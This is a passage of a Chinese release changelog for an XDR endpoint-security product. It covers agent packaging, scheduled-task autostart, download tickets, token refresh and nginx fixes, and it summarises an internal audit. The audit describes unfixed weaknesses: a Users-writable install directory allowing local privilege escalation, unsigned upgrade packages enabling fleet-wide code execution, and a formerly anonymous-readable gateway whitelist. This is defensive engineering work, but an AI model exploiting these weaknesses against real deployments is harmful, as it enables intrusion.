**验证**：`mvn clean install -DskipTests` 全部通过；`npm run build` 通过（含 vue-tsc）；Win7 exe 实机短跑：启动正常、能力探测输出降级摘要、无崩溃；`tools/check_win7_pe.py` 确认 `python38.dll` 且无 PathCch 依赖。

## v2.5.0（2026-12-09）发布包重新基线到 xdr-release-v2.5.0

此前 v2.4.0 - v2.4.2 只有代码提交，前端产物仍在往 `xdr-release-v2.3.0/` 里写，后端 jar 更是 12/3 的旧包（不含票据下载与网关白名单改动）。这版把发布包重新对齐到当前代码，作为后续迭代的基线。

- 新建 `xdr-release-v2.5.0/`，`xdr-frontend/vite.config.ts` 的 `build.outDir` 指向新目录；`.gitignore` 的 `xdr-release-v*/` 通配已覆盖，无需再补规则
- 后端 `mvn clean install -DskipTests` 重打 8 个服务 jar（1 分 11 秒，BUILD SUCCESS），校验结果：`api-gateway` 的 `exclude-paths` 已含 `/api/v1/upgrades/agent-download/*`，`upgrade-service` 含 `AgentTicket` / `AgentDownload` 内部类
- 前端 `npm run build` 产物落到 `xdr-release-v2.5.0/frontend/`，静态资源目录为 `static/`，共 30 秒
- 探针包无代码变更（`git log -- xdr-agent/` 最新一次仍是 v2.3.0），直接复用 `xdr-agent-win.zip`，SHA-256 与上版一致，终端无需重装
- `部署说明.md` 版本头与路径更新为 v2.5.0，新增本版变化段，写明网关 `exclude-paths` 必须放行 `agent-download`、宿主机挂载的 `application.yml` 需同步、旧 `index.html` 缓存会导致一次白屏
- `deploy.sh`、`nginx.conf`、`backend/docker-compose.yml`、`backend/init-sql/` 从上一版沿用（v2.4.x 无 DDL 与编排变更）

**验证建议**：部署后按 `scripts/web_api_check.py` 跑一遍接口巡检，重点看探针下载项的 ZIP 魔数与非零字节数；再用真实浏览器确认 `/assets` 刷新 200、下载出现原生进度。

## v2.4.3（2026-12-09）补齐服务注册/远程升级/基线审计报告与三模块改进设计

这一版只有文档，没有代码改动，目的是把前几次上线过程中口头讨论的结论固定下来，避免后续排期靠记忆。

- `docs/audit_agent_upgrade_baseline_20261209.md`（443 行）：从架构师与安全运营视角审计三块
  - 服务注册：打包阶段把 `agent_id` 置空 + 安装脚本 `Copy-Item -Force` 覆盖 `config.yaml`，重装即变新资产（P0）；计划任务 `RestartOnFailure` 只在非零退出码触发，`taskkill /F`（0x41306）不会被拉起；安装目录授予 Users=Modify 可本地提权替换 exe
  - Win7：exe 内嵌 `python312.dll` 且依赖 `PathCch*` / `api-ms-win-core-path-l1-1-0.dll`，打 KB2999226 也无效；4688 在 Win7 无 `CommandLine`，命令审计降级
  - 远程升级：服务端票据/任务/包管理齐备，但 Agent 端无 `UPGRADE` 指令分支、不轮询 upgrades 任务，网关未放行，线上 0 包 0 任务；且校验和由服务端自算、包无签名，服务端失守即全网 RCE
  - 基线：线上 0 条记录，PROCESS 项比对键带 pid 导致每轮恒判 `modified`
- `docs/design_baseline_policy_compliance_v1.md`（351 行）：基线模板化、策略下发与合规映射的目标态设计，含数据模型、比对键规则、下发回执与合规证据链

**结论**：P0 三项（config 覆盖保护、icacls 收紧、计划任务补 TimeTrigger 守护）尚未修改，列入 v2.5.x 实施项；远程升级 4 件事与包签名约 3.5 天工作量。

## v2.4.2（2026-12-07）静态资源目录改名 static，从根上消除与 /assets 路由撞名

v2.4.1 用两条 nginx 规则绕开了 `/assets` 目录与资产页路由的冲突，属于治标。这次改构建配置治本。

- `xdr-frontend/vite.config.ts` 增加 `build.assetsDir: 'static'`，产物从 `assets/` 迁到 `static/`
- 线上切换为原子操作：旧目录整体移到 `/root/assets-retired-151729` 保留回滚，新 `static/` 就位后再替换 `index.html`
- nginx 的 `location = /assets/` 与 `location ^~ /assets/` 两条临时规则已撤除，恢复单条 `location /`，配置里只留说明性注释
- 验证：`/`、`/assets`、`/assets/`、`/assets/{id}`、`/dashboard`、`/users`、`/static/index-*.js` 全部 200；`index.html` 引用的 js/css 与懒加载 chunk（DashboardView / asset / AppLayout）均 200

**升级注意**：旧页面若仍缓存着改造前的 `index.html`，会去请求已删除的 `/assets/*.js`，浏览器会回退到 SPA 的 `index.html` 导致白屏，刷新一次即恢复。

## v2.4.1（2026-12-07）修复刷新资产页 403，补充真实浏览器端到端脚本

**刷新或直接打开 `/assets` 会 403**

前端静态资源目录叫 `/assets`，资产列表页的 SPA 路由也叫 `/assets`，两者撞名。nginx 只有 `try_files $uri $uri/ /index.html` 时，请求 `/assets` 会被 301 到 `/assets/`，命中真实目录且无 index.html，最终 403 —— 表现是浏览器刷新资产页就白屏。

- 新增 `location = /assets/`（精确）→ 直接返回 `index.html`
- 新增 `location ^~ /assets/`（前缀）→ `try_files $uri /index.html`，静态 JS/CSS 仍按文件命中，其余回退给路由
- 验证：`/assets` 301 → `/assets/` 200、`/assets/index-*.js` 200、`/assets/abc` 200
- 已同步到 `xdr-release-v2.3.0/nginx.conf`，线上 `/etc/nginx/conf.d/default.conf` 已生效（备份 `.bak-20261207b`）

**新增 `scripts/web_e2e.mjs`：真实浏览器端到端验证**

CDP 驱动一个带 `--remote-debugging-port` 的独立 Chrome，覆盖登录、探针下载、令牌续期、九个页面巡检，采 `Browser.downloadProgress` 与 `Network.responseReceived` 做断言。线上实测 19/19 通过。

已知：Chrome 158 的 `chrome://inspect` 「Allow remote debugging for this browser instance」只暴露受限通道（`/json/*` 全 404、WS 不回应），标准 CDP 客户端连不上，必须另起带端口的实例。

## v2.4.0（2026-12-07）探针下载改直链、登录凭证自动续期、修复网关白名单越权

**探针下载：从 blob 改为一次性票据直链**

旧实现是 axios 把 22MB 整包读进内存再生成 blob 存盘，公网要 60 多秒，这期间没有任何进度，用户看到的是"下完了才弹保存框"，中途刷新前功尽弃。

- 新增 `GET /api/v1/upgrades/agent/{platform}/ticket`：管理端令牌换票据，24 字节 `SecureRandom`、5 分钟有效、一次性，顺手清理过期票据
- 新增 `GET /api/v1/upgrades/agent-download/{ticket}`：凭票据下发文件，`exclude-paths` 放行（票据即凭证，JWT 不进 URL）
- 前端改为 `a.href` 直链，浏览器接管下载：立即出进度、不占内存、断点续传可用；是否弹"另存为"由浏览器设置决定
- 票据用后即删，重复使用返回「下载链接无效或已使用」，过期提示重新点击

**登录凭证：把 refreshToken 接上**

后端一直是 access 2h / refresh 7d / 登出拉黑 / 网关拒绝 refresh 访问业务接口，机制完整；但前端从未调用 `/auth/refresh`，401 直接 `localStorage.clear()` 跳登录页，结果每用满 2 小时必掉线。

- `request.ts` 增加 401 自动续期：refreshToken 换新令牌后重放原请求，只重试一次
- 并发请求共享同一个刷新 Promise，避免多请求同时刷新把令牌轮换掉
- 刷新失败才清空并跳登录；刷新接口自身不走该逻辑，避免递归

**安全：修复线上网关白名单越权**

线上 `/root/xdr/backend/application.yml` 的 `exclude-paths` 停留在旧版，把 `/api/v1/assets/**` 与 `/api/v1/policies/**` 整段放开——不带任何凭证请求 `GET /api/v1/assets`、`GET /api/v1/policies` 均返回 200，资产与策略数据可被匿名读取。

- 收紧为 `/api/v1/auth/login`、`/api/v1/auth/refresh`、`/api/v1/auth/agent/register`、`/api/v1/upgrades/agent-download/*`
- Agent 上报路径改由 `isAgentOnlyPath` + Agent 令牌控制（v2.0.0 起探针已带 JWT，无需白名单）
- 实测：assets / policies / alerts 未授权访问全部 401，首页 200
- 注意该文件挂载到容器 `/app/application.yml`，与仓库 `resources/application.yml` 是两份，改动必须同时同步，否则会被下次重启覆盖或长期漂移

**部署与验证**

- 替换 `upgrade-service`、`api-gateway` 两个 jar（旧包备份 `*.jar.bak-20261207`），前端 assets 原子切换（旧目录 `/root/assets-before-ticket-*`）
- 票据签发 200；直链下载 200 / 22,521,440 B / ZIP 头 `PK\x03\x04`；同一票据二次使用 400
- 线上入口 `index-DhwshGvS.js`，下载页走 `/upgrades/agent/{platform}/ticket`，`createObjectURL` 已从产物中消失
- 排障提示：若带令牌仍 401，先查 Redis `token:blacklist:*`——登出过的令牌会被拉黑 2 小时

## v2.3.1（2026-12-07）修复探针下载失败与下载中断

v2.3.0 上线后做全站接口巡检，17 项里 2 项失败，都在探针下载，根因是两处独立问题。

**线上下载 400：部署目录错位**

`GET /api/v1/upgrades/agent/windows` 返回 `探针文件不存在: /app/agent-dist/xdr-agent-win.zip`。容器把宿主 `/root/xdr/agent` 挂到 `/app/agent-dist`，而 v2.3.0 的 zip 没有同步到该目录（`agent-dist` 是 v2.2.3 时期沿用的挂载点），容器内目录为空。

- 补入 `xdr-agent-win.zip`（22,521,440 B，md5 `b2d54568…`），容器内立即可见，无需重启
- 该目录是绑定挂载，**后续每次换包都要同时更新宿主 `/root/xdr/agent/`**，否则页面报错只在下载时暴露
- Linux 包仍未提供，接口按设计返回 400 与打包提示，页面文案已标注"需单独打包"

**前端下载中断：错误文案丢失 + URL 过早回收**

- 原代码 `link.click()` 之后同步 `URL.revokeObjectURL(url)`。实测公网拉 22MB 需 63 秒，这段时间内 URL 已被回收，Chrome/Safari 会直接中断下载并提示"失败 - 网络错误"→ 改为 120 秒后回收
- `responseType: 'blob'` 时失败响应体也是 Blob，原 `catch` 分支读不到 message，只会显示"网络错误"→ 新增 `readErrorMessage` 解析 Blob 内 JSON，可直接看到后端原因
- 去掉 `new Blob([res.data])` 的二次拷贝（22MB 内存翻倍）
- 构建产物 `index-CWcVSXjr.js` / `DownloadView-BPNVcRNt.js` 已切到线上，旧 assets 备份在 `/root/assets-old-120846`

**新增巡检工具**

- `scripts/web_api_check.py`：用管理端令牌跑 17 项只读检查（资产/告警/基线/合规/策略/升级/用户 + 下载专项），下载项校验 ZIP 魔数与字节数，失败打印后端原始响应
- `scripts/web_probe.mjs`：基于 CDP 的真实浏览器巡检（登录、逐页截图、收集 4xx 与 JS 异常、验证下载落盘）。本机浏览器网络沙箱受限未能跑通，代码保留，环境放开即可用

**验证**

- 巡检 16/17 通过（唯一失败项为 Linux 包未提供，属预期）
- 端到端下载：`200`、22,521,440 字节、ZIP 头 `PK\x03\x04`、md5 与发布包一致
- 线上入口指向 `index-CWcVSXjr.js`，下载页 chunk 内含 `setTimeout(()=>URL.revokeObjectURL(r),12e4)`

探针二进制未变更，`AGENT_VERSION` 仍为 `2.3.0`。

## v2.3.0（2026-12-06）探针改为 zip 分发，内置开机自启与故障重启

下载中心原来只下发一个 `xdr-agent-win.exe`，终端侧拿到后还得自己找 `config.yaml`、自己想办法做开机自启，部署动作完全无法标准化，现场很容易出现"exe 拷出来单独跑，配置没带过去"的情况。

**分发形态改为 zip**（与 Linux 侧一致）

- 新增 `xdr-agent/build_release.py`：把 exe、config、安装脚本、说明打成 `xdr-agent-win.zip`；打包时清空 `agent_id` 并写入服务端地址，避免把本机身份带进分发包
- `UpgradeService.loadAgentPackage` / `agentFileName`：windows 从 `xdr-agent-win.exe` 改为 `xdr-agent-win.zip`，接口路径不变
- 下载页文案与文件名改为 ZIP，顺手把写死在页面上的 `v2.2.1` 版本号常量修正（此前已落后两个版本）

**开机自启 + 故障重启**

- `install-service.bat`（UAC 自提权）→ `service.ps1`：注册计划任务 `XDR-Agent`，以 SYSTEM 身份开机启动，进程异常退出后 1 分钟自动拉起（最多 999 次），不限执行时长，单实例
- 未使用 `sc create`：本程序是 PyInstaller 单文件控制台程序，注册成服务后启动会返回 1053（未及时响应控制请求），计划任务能达到同样效果且不引入 nssm 等第三方依赖
- 安装时把文件复制到 `C:\Program Files\XDR-Agent`，并给 Users 组授写权限（登记窗口以普通用户身份运行，需要写 `cache.db` 与日志）
- `uninstall-service.bat`：停任务、结束进程、删任务、删桌面快捷方式
- `service.ps1 -Action dumpxml`：只打印将要注册的任务 XML，便于现场排查环境问题

**新增 `--collect-user` 独立登记模式**

服务化之后 Agent 跑在会话 0，tkinter 界面弹不到用户桌面——如果不管，登记功能等于废掉。因此新增独立入口：`xdr-agent-win.exe --collect-user`，只读配置与已注册令牌，弹窗、上报、退出，不启动采集与调度。安装脚本会在公共桌面创建「XDR 终端登记」快捷方式，未注册终端运行时会明确提示"请先安装服务"。

**踩坑记录**

- `service.ps1` 必须带 UTF-8 BOM，否则 PowerShell 5.1 按 GBK 解读，中文乱码直接导致语法解析失败（`字符串缺少终止符`）
- `.bat` 交给 cmd.exe，中文必须是 GBK，否则窗口里显示乱码
- 二者由 `build_release.py` 在打包时统一转码，源文件保留 UTF-8

**验证**

- 打包产物解压后逐个校验：`service.ps1` / `README.txt` 带 BOM、`collect-user-info.bat` 可被 GBK 正确解码、行尾为 CRLF
- `service.ps1` 语法解析 0 错误；`-Action dumpxml` 输出的 XML 逐项断言通过（SYSTEM、BootTrigger、PT1M×999、PT0S、IgnoreNew、电池不停止）
- exe 行为实测：未注册身份运行 `--collect-user` 弹出提示框「XDR 终端登记」；写入身份后运行弹出登记表单「XDR 终端安全 · 资产登记」
- 新 exe 常驻运行后，服务端 `asset.agent_version` 记录为 `2.3.0`
- **未能在本机实测任务注册与故障重启**：当前环境的安全策略禁止 `schtasks.exe` 运行（Program Blacklist），无法注册计划任务。脚本语法与任务 XML 已校验，但"重启后是否自动拉起"需在未装该策略的终端上确认一次

Agent 版本号与前端展示版本同步升至 `2.3.0`。

## v2.2.5（2026-12-06）修复看门狗把正常采集器误判为"僵死"

实机跑 v2.2.4 时日志每 30 秒刷一批 ERROR：

```
Watchdog: 模块 [Collector_PROCESS/HOST/NETWORK/EXTRA/TRAFFIC] 疑似僵死
```

但同一时间增量采集是正常完成的（PROCESS 26 项 / NETWORK 33 项 / USB 9 项均已上报）。

**根因**：`AgentWatchdog` 的僵死阈值硬编码为 `check_interval * 3` = 90 秒，而采集周期 `collector.asset_interval` 是 300 秒。启动后必然经过一段"上一轮采集已结束、下一轮还没到"的窗口，所有采集器被整批判死；且告警没有去重，每 30 秒重复一条，日志迅速膨胀，运维会误判 Agent 故障。

- `core/watchdog.py`：新增 `stale_after` 参数（默认仍保持 `check_interval * 3`，向后兼容）；新增 `_stale_reported` 集合做告警去重，`heartbeat()` 收到心跳时清除标记，实现自动恢复
- `main.py`：构造时传入 `max(180, asset_interval × 1.5)`（当前配置即 450 秒），确保阈值大于一个完整采集周期

**验证**：压缩时间尺度（check_interval=0.2s / stale_after=0.3s）跑 1.4 秒，同一僵死窗口只输出 1 条 ERROR；补一次 heartbeat 后 `_stale_reported` 清空，恢复正常。

**前端 · 告警详情补全证据链，"调查取证"接上真链路**

告警详情弹窗原来只渲染等级/状态/时间/描述四个字段，而 `alert.raw_event`（Agent 上报的完整事件 JSON）一直存在库里没人读；"调查取证"按钮的点击事件是 `dialogVisible = false`，点它等于点取消。

- 详情弹窗新增「证据明细」：取证报告按维度抽出 `isSuspicious` 条目（持久化/Run、进程伪装、反弹 Shell、文件残留），展示对象与判定依据；运行时告警展示命令行、进程、用户、MITRE 等字段；底部提供可折叠的原始 JSON（非法或缺失时给降级文案）
- 解析逻辑抽到 `src/utils/alertEvidence.ts`，用 16 条断言覆盖两类真实结构（含同义字段去重、正常项过滤、空值/非法 JSON 降级），`node --experimental-strip-types` 直接跑通
- "调查取证"改为调用 `POST /assets/{agentId}/trigger-forensics` 下发 `INTRUSION_SCAN` 指令，提示报告在「资产详情 → 入侵排查」查看（该链路后端与 Agent 侧早已实现，仅前端未接）
- 顺手修掉「误报忽略」下拉项同样没有点击事件的问题（改为置 `IGNORED`）

**发布包按版本隔离**

以往 `v2.2.1`–`v2.2.4` 的产物都塞在 `xdr-release-v2.2.3/` 里，旧目录混着新 exe，回滚时无法判断哪份是哪个版本。自本版起一版一目录：

- 新建 `xdr-release-v2.2.5/`，含 `agent`（2.2.5 exe + 服务器 config）`backend` `frontend` `deploy.sh` `nginx.conf` `部署说明.md`
- `xdr-frontend/vite.config.ts` 的 `build.outDir` 指向该目录，`npm run build` 实测输出正确、旧目录未被改写
- `.gitignore` 由逐版本枚举改为通配 `xdr-release-v*/`、`xdr-releases-*/`，新建发布目录不再需要手工补行

**`init.sql` 补齐 7 库应用账号授权**

线上恢复数据库后出现过「`xdr_asset` 写得进、`xdr_threat` 报 `INSERT command denied`」：`root@'%'` 在历史环境里被单独授权过某个库，而 `DROP DATABASE` 不会清除 `mysql.db` 里的授权行，重建库时不会自动补回来。`init.sql` 此前只有建库建表，没有任何 `GRANT`，全新环境依赖镜像默认授权，一旦账号被局部授权过就会复现。

- 脚本末尾新增授权段：对 `xdr_auth` / `xdr_asset` / `xdr_baseline` / `xdr_threat` / `xdr_policy` / `xdr_upgrade` / `xdr_compliance` 逐库 `GRANT ALL PRIVILEGES TO 'root'@'%'` + `FLUSH PRIVILEGES`，幂等可重复执行
- 注释写明两个易踩前提：`root@'%'` 由 mysql:8.0 镜像 entrypoint 默认创建（报 1410 需先手工建账号）；`docker-entrypoint-initdb.d` 只在数据目录为空时执行，**已上线环境必须手工执行该段**

**验证**：在服务器上以空数据目录起临时 `mysql:8.0` 容器（`--tmpfs /var/lib/mysql`）挂载新脚本执行，结果 7 库 17 表齐备、`SHOW GRANTS` 列出 7 条库级授权、以 `-h 127.0.0.1`（命中 `root@'%'`）向 `xdr_threat.alert` 写入成功无 1142；种子数据用 `HEX()` 核对为合法 UTF-8。临时容器验证后已删除。

Agent 版本号同步升至 `2.2.5`。

## v2.2.4（2026-12-06）Agent 填报数据丢失、登录时间偏移与采集窗口重做

本轮三个现象背后是四个独立缺陷，其中两个只在**打包成 exe** 后才会暴露，源码运行看不出来。

**修复 · 打包后数据文件写进临时目录（填报信息"消失"的根因）**

`comm_manager.py` 与 `user_info/manager.py` 用 `__file__` 推导 `cache.db` / `.secret` 路径。PyInstaller 单文件模式下 `__file__` 指向 `_MEIxxxx` 临时解压目录，进程退出即被清理 —— 用户填写的单位、责任人只存在于那个临时目录里，重启就没了；补传缓存同样丢失，断网后重启无法续传。

- 统一改用 `config.get_base_path()`，与 `config.yaml` / `.agent_token` 口径一致，落在 exe 同级目录
- 实测：exe 目录下正确生成 `cache.db`(20KB) 与 `.secret`

**修复 · 用户信息上报失败后无补报**

`main.py` 只在 `need_register` 时调用 `check_and_collect()`，已注册终端永远不会再检查/补报；`check_and_collect()` 发现本地有记录也只打 debug 日志。首次上报一旦失败（断网、服务端异常），该终端的单位与责任人信息就永久缺失。

- `check_and_collect()` 改为启动时无条件调用
- 本地已有记录时主动补报一次（服务端按 agentId 幂等覆盖）

**修复 · 登录审计时间偏 8 小时**

两个独立原因叠加：

1. `extra_collectors.py` 读 Windows 安全日志 4624 时，直接把 `wevtutil /f:text` 的 `Date:` 原字符串当 `loginTime` 上报。该字段是**本地时间**却带 .NET 的 7 位小数 + `Z` 后缀（`2026-12-06T14:52:40.0120000Z`），前端按 UTC 解析后又 +8 小时。新增 `normalize_event_time()` 统一裁掉时区后缀。
2. 全部容器（mysql + 8 个 Java 服务）默认 `TZ=UTC`，`created_at` 写入的是 UTC，页面显示比实际早 8 小时。compose 中 10 个服务统一补 `TZ=Asia/Shanghai`，历史数据一次性 `+8 HOUR` 修正（41 条 UPDATE，覆盖 7 个库所有 datetime 列）。

**修复 · 资产上报的版本号硬编码**

`main.py` 心跳里写死 `'agentVersion': '2.1.0'`，导致页面始终显示 2.1.0。改为引用 `AGENT_VERSION`（现为 2.2.4）。

**重做 · 用户信息采集窗口**

原实现是裸 tkinter 控件堆叠，且 `save_and_report` 在 Tk 主线程同步调用 `comm.post()` —— 断网时 HTTP 超时 3 次 ×15s 让窗口"未响应"。

- 分组表单（组织信息 / 使用人信息）+ 品牌色头部 + 必填红星 + 灰色占位提示 + 手机号/邮箱格式校验
- 上报移至后台线程，窗口显示「正在上报...」并保持可交互；失败提示"已存本地，恢复后自动补传"
- 弹窗整体改为**后台线程启动**：用户未填写时 Agent 照常采集、心跳、上报，不再卡住启动流程

## v2.2.3（2026-12-04）前端显示错乱修复与 UI 底座补齐

本轮问题大多不是单个页面的写法问题，而是**全局样式缺失或过度覆盖**导致的全站性缺陷，修在 `style.css` 后多个页面同时受益。

**修复 · 全局按钮被过度覆盖（合规/升级表格重叠的根因）**

`.el-button--primary` 用 `!important` 写了 `padding: 12px 28px`、圆角 14px、胶囊阴影，但**没有排除文字按钮**。于是表格里的 `<el-button link type="primary">`（一键加固 / 校验 / 灰度下发）全被撑成 12×28 的大号紫块，把列宽顶破、盖住相邻单元格，表现为"列标题重叠、文字压在一起"。

- 选择器改为 `.el-button--primary:not(.is-link):not(.is-text)`，文字按钮恢复紧凑形态
- 新增 `.el-button--small` 的独立内边距（6px 14px），表格内实心按钮不再撑高行
- 补 `is-plain` 变体：浅紫底 + 紫字，与实心主操作形成层级（此前「刷新」和「上传升级包」长得一模一样）
- 补 `.elite-button.tertiary`、`.shadow-btn`、`.elite-table`、`.elite-dialog`、`.elite-form` 等此前**完全没有定义**的骨架类

**修复 · 全站间距工具类空转**

`mb-10`（14 处）、`mr-2`（8 处）、`mt-1`（8 处）等 class 在各页面模板里大量使用，但**没有一处定义**，一直是无效果的死类。已在全局按 4px 基数补齐 mt/mr/mb/ml/my 与 p/px/py/pb 系列。

**修复 · 合规建议页**

三张统计卡内容互相挤压、被卡片下边界裁切。根因是 `.chart-info` 用 `position: absolute` 且父容器 `.chart-container` 没有高度，绝对定位元素把父容器压成 0 高，文字溢出卡片。

- 三张卡改为 flex 纵向布局，`.stat-card` 撑满列高，`min-height: 200px` 保证等高等宽
- 仪表盘改用 `:show-text="false"`，中心数值由 `.gauge-center` 覆盖（父容器有真实高度，不再塌陷）
- 卡片标题限制两行 + 徽章 `white-space: nowrap`，长标题（等保 2.0 三级-终端安全）不再与徽章重叠
- 「一键加固」改为小号实心按钮、**白字**（#4F46E5 上对比度 6.3:1），通过项自动置灰
- 「受影响资产」原本点出"资产详情过滤开发中"的占位提示，改为跳转资产台账

**修复 · 远程升级页**

两栏各占 `span="12"`，表格只有约 500px 宽，却要塞 5 列（最小总宽 626px），导致列标题重叠、`fixed="right"` 的操作列浮在「变更说明」文字上。

- 改为纵向堆叠（各占整行），表格宽度翻倍，列宽重新分配
- 「变更说明」列 `min-width: 320`，单元格最多两行、超出省略，完整内容走 `title` 悬浮
- 操作列去 `fixed`，改为「校验」（描边）+「灰度下发」（主色实心）两个并排小按钮
- 新增 `formatDateTime`，`2026-12-03T17:08` 统一显示为 `2026-12-03 17:08`

**修复 · 其它页面**

- 防护策略页：`.header-actions` 缺 flex 定义，「当前版本 v4」被「保存并下发」按钮压住，已分离
- 用户管理页：`.el-select` 自身无宽度（只有内部 wrapper 设了 160px），角色下拉被压成空白小方块，占位文字不可见
- 基线审计页：「最近偏差」卡片直接渲染 ISO 串，`2026-12-03T13:06:42` 带 `T` 且溢出卡片右边界

**修复 · 用户真实姓名乱码（双重编码）**

用户表 `real_name` 存成了 `ç³»ç»Ÿç®¡ç†å‘˜`，十六进制以 `C3A7C2B3` 开头 —— `系统管理员` 的 UTF-8 字节被当成 Latin-1 又编码了一次。已用 `CONVERT(CAST(CONVERT(col USING latin1) AS BINARY) USING utf8mb4)` 还原，全库排查仅此一行受影响。

根因是 `init.sql` 建库建表都声明了 `utf8mb4`，但**没有 `SET NAMES utf8mb4`**，用 `mysql -e "source init.sql"` 执行时客户端连接是 latin1，中文被二次编码。已补 `SET NAMES utf8mb4`，并把 7 个服务的 JDBC `characterEncoding` 从 `utf8`/`utf-8` 统一为 `utf8mb4`。

**验证**：`vue-tsc --noEmit` 通过；浏览器逐页复核合规 / 升级 / 资产 / 告警 / 策略 / 用户 / 基线 / 下载 8 个页面，确认统计卡等高、表格列不重叠、按钮白字清晰、时间格式统一、乱码消除。

## v2.2.2（2026-12-04）页面巡检发现的显示缺陷修复

按 `docs/local_test_guide.md` 的 6.2 清单用真实浏览器逐页巡检，修掉 4 处前端显示问题：

- **顶栏用户名显示成 `undefined`**：登录响应里的用户名字段是 `loginName`，前端取的是 `data.username`，拿到 `undefined` 后又被写进 localStorage，成了字符串 `"undefined"`，从此每次读缓存都显示出来。改为按 `loginName → username → realName → 输入值` 兜底，并过滤历史遗留的 `"undefined"` / `"null"` 脏值。
- **资产卡片心跳时间未格式化**：后端返回 ISO 串 `2026-12-04T17:41:49`（用 `T` 分隔），原实现 `split(' ')[1]` 取不到值会原样输出整串。改用 dayjs 解析，卡片显示 `12-04 17:46`。
- **概览统计卡的环比百分比是写死的**：`2.1% / 0.5% / 12.4% / 8.7%` 四个数字来自代码常量，与真实数据无关，会误导态势判断。改为服务端未提供环比时不渲染，同时给标签加 `white-space: nowrap`，避免卡片变窄后「待处理威胁」折成两行。
- **下载页探针版本号写死 `v2.1.0`**：与实际产物（v2.2.1）不一致，改为 `agentVersion` 变量并注明需与 `comm_manager.py` 的 `AGENT_VERSION` 同步。

**巡检结论（未发现问题的项）**：卡片/列表视图切换、勾选导出与全量导出（CSV 带 BOM、15 行数据、Excel 中文正常）、资产画像六项指标与指纹、策略加载与保存（版本 v3 → v4 即时递增）、合规检查项与通过率、升级包列表与校验入口、用户列表、告警列表 38 条。

**已知限制**：基线页当前仅 6 条记录，未触发分页控件，翻页逻辑未在浏览器实测；资产磁盘字段为空时卡片显示 `--`，属数据未上报而非渲染缺陷。

## v2.2.1（2026-12-03）修复终端代理劫持导致上报超时

**修复 · Agent 通信被系统代理劫持**
- 现象：终端上 Agent 持续报 `HTTPConnectionPool(host='127.0.0.1', port=7897): Read timed out`，事件全部堆在本地缓存里反复重试，服务端收不到资产、告警与合规结果。
- 根因：`requests.Session()` 默认 `trust_env=True`，会读取 `HTTP_PROXY` / `HTTPS_PROXY` 与 Windows 注册表代理设置。终端装了 Clash / Mihomo 这类代理软件（默认本地端口 7897）时，Agent 的管控流量被一并转进本地代理，于是出现「连接建得起来但拿不到响应」的读超时。
- 修复：管控流量默认直连，不再沿用系统代理（`comm.trust_env: false`）；确需经代理访问服务端的场景用 `comm.proxy` 显式指定，例如 `http://127.0.0.1:7897`。
- 启动时打印处置结果：检测到系统代理会明确提示「Agent 管控流量改为直连」，现场排障不必再猜。

**修复 · 请求超时可配**
- 新增 `comm.timeout`（默认 15s），注册、事件上报、缓存补传统一使用；原先硬编码 10s，弱网或跨地域部署下偏紧。

**其他**
- Agent 版本号对齐发布版本（`2.1.0` → `2.2.1`），服务端资产详情不再显示落后版本。

**验证**
- 死代理对照实验：默认 Session 请求报 `ProxyError`，修复后同一目标返回 HTTP 401，确认已绕过代理直连。
- 打包 exe 在 `HTTP_PROXY` 指向死端口的环境下实测：注册成功、心跳成功、策略应用 v3、资产上报 477 项。
- 配置回写（含 `re_register: true` 换 ID 路径）：注释、空行与字段顺序完整保留，仅 `agent_id` 与 `re_register` 两行变化。

## v2.2.0（2026-12-03）资产台账与静态功能真实化

**新增 · 资产台账**
- 资产页新增卡片式台账视图（可与列表视图切换），卡片展示主机名、IP、单位/责任人、内存磁盘架构、健康分与在线状态，点击进入详情。
- 详情页新增「资产画像」区：健康分仪表、进程/端口/软件/USB/基线偏差/活跃告警六项指标、资产指纹与使用人信息。
- 新增 `GET /api/v1/assets/export`：按当前筛选条件导出 CSV（带 BOM，Excel 直接打开），支持 `ids` 导出勾选项；列表与导出共用 `buildAssetQuery`，避免筛选条件两处漂移。

**修复 · 静态功能接真实数据**
- 策略页：原先 `saveAllPolicies()` 只弹「已成功下发」提示、`onMounted` 里只有一行注释，策略从不落库。现改为加载 `GET /policies`、保存 `POST /policies`，并显示当前版本号。
- 合规页：整页 `findings` 为硬编码演示数据（含 `10.0.2.15`、`password.txt` 等痕迹）。现改为按资产拉取 `GET /compliance/results/{agentId}`，解析 details 渲染，支持导出 CSV 报告。
- 用户页：3 个写死用户改为 `GET /auth/users`，角色中英文映射、关键字与角色筛选生效。
- 概览页：趋势图与等级分布图原为硬编码数组，现接 `GET /alerts/stats` 的 `trend7d` / `byLevel`，无数据日期补 0。
- 下载页：原先指向 `/downloads/xdr-agent-win.exe`（public 与 nginx 均无此目录，点击必然 404），安装命令还写死 `111.229.201.185` 且 `--silent` 参数在 Agent 中并不存在。现改为走后端 `GET /api/v1/upgrades/agent/{platform}` 下发。

**新增 · 后端能力**
- `GET /api/v1/upgrades/agent/{platform}`：直接下发探针产物，路径由 `XDR_AGENT_DIR` 配置，缺文件时返回明确路径提示而非裸 404。
- 基线列表支持分页：`GET /baselines?page=1&size=20` 返回分页结构，不传 page 保持原数组行为（兼容脚本）。
- 合规结果上报时 `standardId` 留空则自动绑定默认标准，Agent 无需访问用户态的标准列表接口。

**新增 · Agent**
- `PolicySync`：定时拉取 `GET /policies/effective/{agentId}`，按版本号变化应用命令检测等级、告警推送等级与勒索防护开关；拉取失败保留上一次生效配置。
- `ComplianceChecker`：Windows 检查口令复杂度、登录锁定阈值、进程创建审核、自启动项数量；Linux 检查 pwquality 与 auditd。读不到实据判 WARNING 而非 FAIL，避免误伤。
- 网关补齐 Agent-only 路径：`POST /compliance/results`、`GET /policies/effective/*`，并对 effective 路径做归属校验。

**修复 · 配置与体验**
- `save_config` 改为按行替换 agent 段标量，保留用户注释与字段顺序（原先 `yaml.dump` 整体重写，注释、空行、顺序全丢）。
- 健康分配色纠正：`riskScore` 实为 100 减扣分的健康分，原前端 `>70` 显示红色，会把健康终端标成高危。
- 详情页 `formatDateTime(undefined)` 会返回当前时间，导致缺失心跳的资产显示成「刚刚在线」，已修正为空。
- 请求默认超时 10s → 20s，并对 blob 响应跳过 `code` 校验（原先导出/下载会因无 `code` 字段被误判失败）。

**测试**
- 冒烟 29/29 通过；新增验证：资产 CSV 导出、基线分页、探针下载（26MB PE）、策略保存版本递增、合规结果落库、策略实时应用。

## v2.1.0（2026-12-03）P1 功能闭环：基线比对服务端化、检测分级、升级包校验

**后端 · 基线闭环**
